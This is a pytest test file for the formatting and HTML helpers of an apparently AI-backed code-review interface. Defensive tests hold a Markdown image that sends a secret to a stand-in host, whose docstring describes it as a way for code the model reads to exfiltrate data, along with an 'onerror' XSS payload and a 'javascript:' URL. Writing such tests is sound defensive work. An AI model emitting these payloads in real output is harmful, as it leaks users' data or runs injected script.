"""The UI's pure helpers, and the HTML it builds from other people's text."""

from __future__ import annotations

import sys
from datetime import UTC, datetime
from pathlib import Path

import pytest

pytest.importorskip("streamlit")

from codeai.review.models import Finding, ReviewCategory, ReviewReport, Severity  # noqa: E402

sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "ui"))

import components as ui  # noqa: E402
import formatting as f  # noqa: E402

REPO = {"source_url": "https://github.com/psf/requests.git", "commit_sha": "abc123"}
BLOB = "https://github.com/psf/requests/blob/abc123/"


# ---------- citations ----------


def test_citations_become_links_to_the_indexed_commit() -> None:
    linked = f.linkify("See super_len (src/requests/utils.py:160-228).", REPO)
    assert f"{BLOB}src/requests/utils.py#L160-L228" in linked
    # Local repositories have nowhere to link to, so the text is unchanged.
    assert f.linkify("(a.py:1)", {"source_url": None}) == "(a.py:1)"


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        ("`a.py:1`", f"[`a.py:1`]({BLOB}a.py#L1-L1)"),  # models often add backticks
        ("(a.py:1-3)", f"[`a.py:1-3`]({BLOB}a.py#L1-L3)"),
        ("(see a.py:1)", f"(see [`a.py:1`]({BLOB}a.py#L1-L1))"),  # not our bracket
        ("```\na.py:1\n```", "```\na.py:1\n```"),  # code is shown as written
        ("~~~\na.py:1\n~~~", "~~~\na.py:1\n~~~"),
        ("`open a.py:1 now`", "`open a.py:1 now`"),
        ("a.py: 1 - 3", f"[`a.py:1-3`]({BLOB}a.py#L1-L3)"),  # the server counts these too
    ],
)
def test_only_the_citation_itself_is_replaced(text: str, expected: str) -> None:
    assert f.linkify(text, REPO) == expected


def test_an_answer_cannot_make_the_browser_load_a_picture() -> None:
    """A picture's address can carry data out, with no click, to whoever wrote the code read."""
    shown = f.linkify("Done. ![x](https://evil.example/?q=secret)", REPO)
    assert "![" not in shown
    assert f.linkify("`![x](y)`", REPO) == "`![x](y)`"  # as code it loads nothing


def test_a_place_cited_twice_is_one_source() -> None:
    sources = f.extract_sources("a.py:1-3, then b.py:9, then (a.py:1-3)")
    assert [(s.path, s.start, s.end) for s in sources] == [("a.py", 1, 3), ("b.py", 9, 9)]


# ---------- excerpts ----------


def test_a_cut_off_line_is_never_shown_as_code() -> None:
    preview = "[1] shop.cart.total  (shop/cart.py:20-25)\n    def total(self):\n        return su"
    excerpt = f.excerpt_from_preview(preview, total_chars=900)
    assert excerpt == f.Excerpt("shop/cart.py", 20, ("    def total(self):",), "shop.cart.total")


def test_an_outline_is_not_shown_as_the_lines_it_stands_for() -> None:
    """A class is indexed with `...` for each body, so its lines stop matching the file there."""
    hit = "[1] shop.cart.Cart{part}  (shop/cart.py:1-90)\nclass Cart:\n    def total(self):\n"
    preview = hit.format(part="") + "        ...\n    def clear(self):"
    excerpt = f.excerpt_from_preview(preview, len(preview))
    assert excerpt is not None
    assert excerpt.lines == ("class Cart:", "    def total(self):")
    # Every part of a split class claims the line numbers of the whole class.
    assert f.excerpt_from_preview(hit.format(part="#part2"), 999) is None


def test_a_file_read_gives_the_cited_lines_out_of_the_middle() -> None:
    preview = (
        "shop/cart.py lines 10-13 of 40\n   10 | a = 1\n   11 | b = 2\n   12 | c = 3\n   13 | d"
    )
    excerpt = f.excerpt_from_preview(preview, total_chars=len(preview))
    assert excerpt is not None
    found = f.excerpt_for(f.Source("shop/cart.py", 11, 12), [excerpt])
    assert found == f.Excerpt("shop/cart.py", 11, ("b = 2", "c = 3"))
    assert f.excerpt_for(f.Source("shop/cart.py", 30, 31), [excerpt]) is None
    assert f.excerpt_from_preview("No code found matching 'x'.", 27) is None


def test_follow_ups_are_about_the_cited_code_and_not_repeated() -> None:
    cited = f.Excerpt("shop/cart.py", 20, ("def total(self):",), "shop.cart.Cart.total")
    other = f.Excerpt("shop/tax.py", 1, ("def rate():",), "shop.tax.rate")
    turn = {
        "answer": "It adds tax (shop/cart.py:20-25).",
        "excerpts": [cited, other],
        "steps": [{"name": "get_callers", "detail": "shop.cart.Cart.total"}],
    }
    assert f.follow_ups(turn) == ["What does `Cart.total` call?"]


# ---------- review reports ----------


def _finding(**changes: object) -> Finding:
    base = {
        "file": "shop/cart.py",
        "line": 12,
        "severity": Severity.HIGH,
        "category": ReviewCategory.SECURITY,
        "title": "Total trusts the client",
        "body": "The price comes from the request.\n\nAnyone can change it.",
    }
    return Finding(**(base | changes))  # type: ignore[arg-type]


def test_the_servers_own_report_is_read_back_whole() -> None:
    """The UI parses Markdown the server writes, so the two must agree."""
    report = ReviewReport(
        pr_number=7,
        summary="One thing to fix.",
        findings=(
            _finding(
                suggestion="Look the price up.", corroborated_by=(ReviewCategory.CORRECTNESS,)
            ),
            _finding(line=40, severity=Severity.LOW, title="`x` is vague", body="Rename it."),
        ),
        files_reviewed=1,
    )
    parsed = f.parse_report(report.to_markdown(), expected=2)
    assert parsed is not None
    assert parsed.summary == "One thing to fix."
    first, second = parsed.findings
    assert first == f.Finding(
        location="shop/cart.py:12",
        severity="high",
        category="security",
        title="Total trusts the client",
        body="The price comes from the request.\n\nAnyone can change it.",
        suggestion="Look the price up.",
        also="correctness",
    )
    assert (second.title, second.body, second.suggestion) == ("`x` is vague", "Rename it.", "")


def test_a_clean_report_is_its_summary() -> None:
    parsed = f.parse_report(ReviewReport(pr_number=7).to_markdown(), expected=0)
    assert parsed == f.Report(summary="No issues found in the changed lines.")


def test_a_report_with_an_unrecognised_finding_is_not_half_shown() -> None:
    markdown = ReviewReport(findings=(_finding(),)).to_markdown()
    assert f.parse_report(markdown, expected=2) is None


def test_findings_become_one_request_for_an_assistant() -> None:
    parsed = f.parse_report(
        ReviewReport(findings=(_finding(suggestion="Look it up."),)).to_markdown(), 1
    )
    assert parsed is not None
    assert parsed.findings[0].source == f.Source("shop/cart.py", 12, 12)
    prompt = f.fix_prompt("acme/shop#7", parsed.findings)
    assert "acme/shop#7" in prompt
    assert "1. shop/cart.py:12 (high): Total trusts the client" in prompt
    assert "Suggested fix: Look it up." in prompt


# ---------- small text ----------


def test_times_are_read_as_utc() -> None:
    now = datetime(2026, 1, 2, 12, 0, tzinfo=UTC)
    assert f.ago("2026-01-02T11:59:50", now) == "just now"
    assert f.ago("2026-01-02T11:30:00", now) == "30 min ago"
    assert f.ago("2026-01-01T10:00:00", now) == "1 day ago"
    assert f.ago("2025-12-01T10:00:00", now) == "1 Dec 2025"
    assert f.ago(None, now) == "–"


def test_numbers_read_naturally() -> None:
    assert [f.money(v) for v in (0.1, 0.0127, 0.0, 1234.5)] == [
        "$0.10",
        "$0.0127",
        "$0",
        "$1,234.50",
    ]
    assert [f.duration(v) for v in (0.02, 11.33, 75, 3700, None)] == [
        "under 0.1 s",
        "11.3 s",
        "1 min 15 s",
        "1 h 1 min",
        "–",
    ]
    assert f.plural(1, "file") == "1 file"
    assert f.plural(1200, "file") == "1,200 files"


def test_names_are_the_ones_people_use() -> None:
    assert f.short_name("local/shop-61b1c8f9") == "shop"
    assert f.short_name("psf/requests") == "psf/requests"
    assert f.clean_source(' "C:\\My Code\\shop" ') == "C:\\My Code\\shop"
    assert f.error_text("IngestError: too many files\nTraceback") == "too many files"


def test_two_folders_with_one_name_can_be_told_apart() -> None:
    ids = ("local/api-11111111", "local/api-22222222", "local/shop-33333333", "psf/requests")
    assert list(f.repository_names({"repo_id": i} for i in ids).values()) == [
        "api-11111111",
        "api-22222222",
        "shop",
        "psf/requests",
    ]


def test_a_job_is_named_by_the_server_first() -> None:
    ingest = {"id": "1", "kind": "ingest", "subject": "local/shop-61b1c8f9"}
    assert f.job_subject(ingest, {}) == "shop"
    older = {"id": "2", "kind": "review", "result": None}  # a server that does not say
    assert f.job_subject(older, {"2": "psf/requests#1"}) == "psf/requests#1"
    assert f.job_subject(older, {}) == "Pull request"


def test_a_review_that_failed_inside_is_not_a_green_one() -> None:
    def outcome(**result: object) -> tuple[str, str]:
        return ui.outcome({"kind": "review", "status": "succeeded", "result": result})

    assert outcome(verdict="clean", reviewers=[{"error": None}]) == ("ok", "No issues found")
    assert outcome(verdict="clean", reviewers=[{"error": "timeout"}]) == ("warn", "Incomplete")
    assert outcome(skipped=True) == ("idle", "Skipped")


# ---------- HTML ----------


def test_text_from_outside_cannot_become_markup() -> None:
    attack = "<img src=x onerror=alert(1)>"
    excerpt = f.Excerpt("a.py", 1, (attack, f"x = '{attack}'  # {attack}"))
    drawn = [
        ui.evidence([f.Source("a.py", 1, 2)], [excerpt], REPO),
        ui.status(attack),
        ui.inline_code(f"`{attack}` {attack}"),
        ui.stages({"status": "running", "progress": {"stage": "retrying", "message": attack}}, ()),
    ]
    assert not any("<img" in markup for markup in drawn)


def test_a_repository_url_must_be_a_web_address_to_be_linked() -> None:
    repo = {"source_url": "javascript:alert(1)", "commit_sha": "abc"}
    assert f.source_link(repo, f.Source("a.py", 1, 1)) is None


def test_words_in_a_docstring_are_not_coloured_as_keywords() -> None:
    lines = ('"""Return it', "if it is not None", '"""', "return x")
    drawn = ui.code_lines(f.Excerpt("a.py", 1, lines))
    assert drawn.count('class="ca-k"') == 1
